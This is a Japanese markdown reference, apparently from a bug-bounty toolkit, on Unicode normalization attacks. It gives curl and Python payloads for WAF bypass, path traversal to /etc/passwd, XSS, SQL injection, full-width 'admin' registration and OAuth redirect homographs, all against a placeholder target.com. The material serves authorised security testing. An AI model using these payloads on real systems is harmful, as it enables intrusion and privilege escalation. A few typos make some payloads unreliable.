# Unicode 正規化攻撃パターン

## 概要

Unicode 正規化攻撃は、文字エンコーディングの正規化処理の違いを悪用する技術である。PortSwigger の「Top 10 Web Hacking Techniques 2023」で第4位にランクインした手法であり、WAF バイパス、認証バイパス、パス操作など多様な攻撃ベクタを持つ。

参考: https://portswigger.net/research/top-10-web-hacking-techniques-of-2023

---

## Unicode 正規化形式の種類

| 形式 | 名称 | 説明 |
|------|------|------|
| NFC | Canonical Decomposition, Canonical Composition | 最も一般的。合成済み文字を使用 |
| NFD | Canonical Decomposition | 文字を基底文字+結合文字に分解 |
| NFKC | Compatibility Decomposition, Canonical Composition | 互換文字を正規文字に変換（全角→半角等） |
| NFKD | Compatibility Decomposition | NFKC の分解版 |

---

## WAF バイパス

### Overlong UTF-8 エンコーディング

本来1バイトで表せる文字を複数バイトで表現する（RFC 3629 では禁止されているが、古い実装では受け入れる場合がある）。

```
通常の .:  0x2E
Overlong: %C0%AE  (2バイト)
Overlong: %E0%80%AE (3バイト)
Overlong: %F0%80%80%AE (4バイト)
```

テスト例:

```bash
# パストラバーサル WAF バイパス
curl "https://target.com/api/files?path=..%2Fetc%2Fpasswd"      # 通常（WAF でブロック）
curl "https://target.com/api/files?path=..%C0%AEetc%C0%AEpasswd"  # Overlong UTF-8

# スラッシュの Overlong エンコーディング
# / = 0x2F → %C0%AF (overlong)
curl "https://target.com%C0%AFetc%C0%AFpasswd"

# ドットの Overlong エンコーディング
# . = 0x2E → %C0%AE (overlong)
curl "https://target.com/api/..%C0%AE..%C0%AEetc/passwd"
```

### 全角英数字（NFKC 正規化後に半角に変換）

```
全角文字 → NFKC 正規化 → 半角文字
ａｄｍｉｎ → admin
＜ｓｃｒｉｐｔ＞ → <script>
ＳＥＬＥＣＴｒ → SELECT  (SQL インジェクション)
```

テスト例:

```bash
# WAF が < > をブロックする場合、全角で試みる
# ＜script＞alert(1)＜/script＞
curl "https://target.com/search?q=%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E"

# SQL インジェクション（全角で入力後 NFKC で半角に変換される場合）
# ＵＮＩＯＮｒＳＥＬＥＣＴ
PAYLOAD="$(python3 -c "print('\uff35\uff2e\uff29\uff2f\uff2e \uff33\uff25\uff2c\uff25\uff23\uff34')")"
```

### Unicode 制御文字

```
U+202A: LEFT-TO-RIGHT EMBEDDING (LRE)
U+202B: RIGHT-TO-LEFT EMBEDDING (RLE)
U+200B: ZERO WIDTH SPACE
U+FEFF: BYTE ORDER MARK (BOM)
U+00AD: SOFT HYPHEN
```

テスト例:

```bash
# ゼロ幅文字を keyword の間に挿入して WAF をバイパス
# SELECT → S​E​L​E​C​T (間にU+200Bを挿入)
python3 -c "
keyword = 'SELECT'
zwsp = '\u200b'
bypass = zwsp.join(keyword)
print(f'バイパスペイロード: {repr(bypass)}')
"

# BOM を先頭に付加
curl "https://target.com/api?q=%EF%BB%BFadmin"
```

---

## 認証バイパス

### 全角文字での管理者名入力

アプリケーションが入力を NFKC/NFKD で正規化してからチェックする場合、全角の `admin` でロールチェックをバイパスできる可能性がある。

```python
# Python でのテスト
import unicodedata

# 全角 admin
fullwidth_admin = "ａｄｍｉｎ"
# NFKC 正規化後は "admin" になる
normalized = unicodedata.normalize("NFKC", fullwidth_admin)
print(normalized)  # admin

# テストすべきバリアント
variants = [
    "ａｄｍｉｎ",           # 全角
    "𝒂𝒅𝒎𝒊𝒏",           # Mathematical Script Small
    "𝑎𝑑𝑚𝑖𝑛",           # Mathematical Italic Small
    "ᴀᴅᴍɪɴ",           # Small Capital
    "admin\u0000",      # Null byte suffix
    "\u0041\u0064\u006d\u0069\u006e",  # ASCII だが明示的に Unicode
]
```

```bash
# curl でのテスト（全角 admin）
curl -X POST "https://target.com/login" \
  -d "username=%EF%BD%81%EF%BD%84%EF%BD%8D%EF%BD%89%EF%BD%8E&password=test"

# ユーザー登録時に全角 admin で登録 → NFKC 正規化後に admin として扱われる
curl -X POST "https://target.com/register" \
  -d "username=%EF%BD%81%EF%BD%84%EF%BD%8D%EF%BD%89%EF%BD%8E&password=test123"
```

### IDN ホモグラフ攻撃

Unicode のホモグラフ文字（見た目が同じで異なるコードポイント）を使った攻撃。

```
a (U+0061, ASCII)  vs  а (U+0430, Cyrillic)
e (U+0065, ASCII)  vs  е (U+0435, Cyrillic)
o (U+006F, ASCII)  vs  о (U+043E, Cyrillic)
p (U+0070, ASCII)  vs  р (U+0440, Cyrillic)

例: admin (ASCII) vs аdmin (先頭がキリル文字)
```

```bash
# ホモグラフを使ったユーザー名登録テスト
# а (キリル文字) + dmin を登録し、admin 専用リソースへのアクセスを確認
python3 -c "
username = '\u0430dmin'  # キリル文字 а + dmin
import urllib.parse
print(urllib.parse.quote(username))
"
```

---

## ドメイン検証バイパス

### redirect_uri に Unicode ドメイン

OAuth の redirect_uri バリデーションで Unicode ドメインが許可リストと異なる正規化をされる場合にバイパスが可能。

```bash
# IDN エンコーディングを使ったリダイレクト URI バイパス
# target.com の似せドメイン（ホモグラフ）
# tаrget.com = t + キリル а + rget.com

# OAuth redirect_uri バイパス
curl "https://target.com/oauth/authorize?\
client_id=CLIENT_ID&\
redirect_uri=https://tаrget.com/callback&\
response_type=code&\
scope=read"

# open redirect の Unicode バイパス
# next パラメータのドメイン検証バイパス
curl "https://target.com/login?next=https://tаrget.com/steal"
```

### パストラバーサルの正規化バイパス

```bash
# サーバー側で URL を正規化してからバリデーションする場合
# %2F (/) が正規化後に / になることを利用
curl "https://target.com/api/user/%2e%2e%2fsecret"

# 二重エンコーディング
curl "https://target.com/api/user/..%252f..%252fsecret"  # %25 = %

# Unicode スラッシュ代替文字
# U+2215 (DIVISION SLASH), U+2044 (FRACTION SLASH)
curl "https://target.com/api/user/..%E2%88%95..%E2%88%95secret"
```

---

## 正規化形式の差異の悪用

### NFC vs NFD の差異

```python
import unicodedata

# ä (U+00E4) = NFC で1文字
nfc = "\u00e4"  # ä

# ä = NFD で2文字 (a + combining umlaut)
nfd = "\u0061\u0308"  # a + ̈

# NFC と NFD は同じ文字だが、バイト列が異なる
print(len(nfc))  # 1
print(len(nfd))  # 2
print(nfc == nfd)  # False
print(unicodedata.normalize("NFC", nfd) == nfc)  # True

# アプリケーションが NFC でバリデーション後に NFD で比較する場合
# または その逆の場合にバイパスが発生
```

```bash
# NDFスクリプトのテスト
python3 - <<'EOF'
import requests
import unicodedata

# ユーザー名 "admin" の NFD バリアント
admin_nfd = unicodedata.normalize("NFD", "admin")
print(f"NFD: {repr(admin_nfd)}")

# NFC と NFD でユーザー名を登録してみる
for form in ["NFC", "NFD", "NFKC", "NFKD"]:
    username = unicodedata.normalize(form, "admin")
    r = requests.post("https://target.com/register",
                     json={"username": username, "password": "test123"})
    print(f"{form}: {r.status_code} - {r.text[:100]}")
EOF
```

### NFKC での文字折り畳み

```python
# NFKC 正規化で複数の文字が同一になるケース
import unicodedata

test_chars = [
    "\u00B5",  # µ (MICRO SIGN) → μ (GREEK SMALL LETTER MU) in NFKC
    "\u2126",  # Ω (OHM SIGN) → Ω (GREEK CAPITAL LETTER OMEGA)
    "\uFB01",  # ﬁ (LATIN SMALL LIGATURE FI) → fi
    "\u2163",  # Ⅳ (ROMAN NUMERAL FOUR) → IV
    "\u00B2",  # ² (SUPERSCRIPT TWO) → 2
    "\uFF10",  # ０ (FULLWIDTH DIGIT ZERO) → 0
]

for char in test_chars:
    nfkc = unicodedata.normalize("NFKC", char)
    print(f"U+{ord(char):04X} ({char}) → {repr(nfkc)}")
```

---

## 検出ロジック

```python
#!/usr/bin/env python3
"""Unicode 正規化バイパスの自動検出"""
import unicodedata
import requests
import itertools

def generate_unicode_variants(text):
    """入力テキストの Unicode バリアントを生成"""
    variants = set()

    # 正規化形式のバリアント
    for form in ["NFC", "NFD", "NFKC", "NFKD"]:
        variants.add(unicodedata.normalize(form, text))

    # 全角変換
    fullwidth = ""
    for char in text:
        if 'a' <= char <= 'z':
            fullwidth += chr(ord(char) - 0x20 + 0xFF41)
        elif 'A' <= char <= 'Z':
            fullwidth += chr(ord(char) - 0x41 + 0xFF21)
        else:
            fullwidth += char
    variants.add(fullwidth)

    # ゼロ幅スペース挿入
    zwsp_variant = "\u200b".join(text)
    variants.add(zwsp_variant)

    return variants - {text}  # 元のテキストを除く

def test_waf_bypass(target_url, param, payload):
    """WAF バイパスをテスト"""
    # 通常のペイロード
    normal_resp = requests.get(target_url, params={param: payload})

    # バリアントをテスト
    for variant in generate_unicode_variants(payload):
        resp = requests.get(target_url, params={param: variant})
        if resp.status_code != normal_resp.status_code:
            print(f"[BYPASS] Variant: {repr(variant)}")
            print(f"  Normal: {normal_resp.status_code}, Bypass: {resp.status_code}")

# 使用例
test_waf_bypass("https://target.com/search", "q", "<script>alert(1)</script>")
test_waf_bypass("https://target.com/api", "path", "../etc/passwd")
```

---

## テスト手順

```bash
# 1. Unicode バイパスチェックスクリプトの実行
./scripts/scanner/unicode_bypass.sh TARGET_URL

# 2. 手動テスト（全角文字での管理者アクセス）
# ブラウザの開発者ツールで username フィールドに全角文字を入力

# 3. WAF バイパステスト
python3 - <<'EOF'
import requests

payloads = [
    "<script>",
    "＜script＞",           # 全角
    "<ｓｃｒｉｐｔ>",        # 混在
    "\u003cscript\u003e",   # Unicode エスケープ
    "%3Cscript%3E",         # URL エンコード
    "%C0%BCscript%C0%BE",   # Overlong UTF-8
]

for p in payloads:
    r = requests.get("https://target.com/search", params={"q": p})
    if p in r.text or "<script" in r.text.lower():
        print(f"[POSSIBLE XSS] Payload: {repr(p)}")
    print(f"Status: {r.status_code}, Payload: {repr(p[:30])}")
EOF

# 4. ユーザー名正規化バイパス（管理者権限昇格）
# 全角 admin でアカウント登録 → admin リソースへのアクセス確認
```

---

## ツール/スクリプト連携

```bash
# Unicode バイパスチェック
./scripts/scanner/unicode_bypass.sh TARGET_URL PARAMETER

# XSS チェック（Unicode バリアント含む）
./scripts/scanner/xss_check.sh TARGET_URL

# WAF バイパス全般
cat references/attack_patterns/authz_bypass_patterns.md
```

---

## 報奨金傾向

| 脆弱性 | 影響度 | 報奨金レンジ |
|--------|--------|-------------|
| 管理者権限バイパス（全角文字） | Critical | $5,000 - $30,000 |
| OAuth redirect_uri バイパス | High | $2,000 - $10,000 |
| WAF バイパス → XSS | High | $2,000 - $10,000 |
| WAF バイパス → SQLi | High-Critical | $3,000 - $20,000 |
| パストラバーサル（Unicode） | High | $2,000 - $10,000 |
| 認証バイパス（ホモグラフ） | High | $2,000 - $10,000 |

---

## 参考資料

- PortSwigger: https://portswigger.net/research/unicode-normalization-vulnerabilities
- Top 10 Web Hacking Techniques 2023 #4
- 関連スクリプト: `scripts/scanner/unicode_bypass.sh`
- 関連パターン: `references/attack_patterns/authz_bypass_patterns.md`
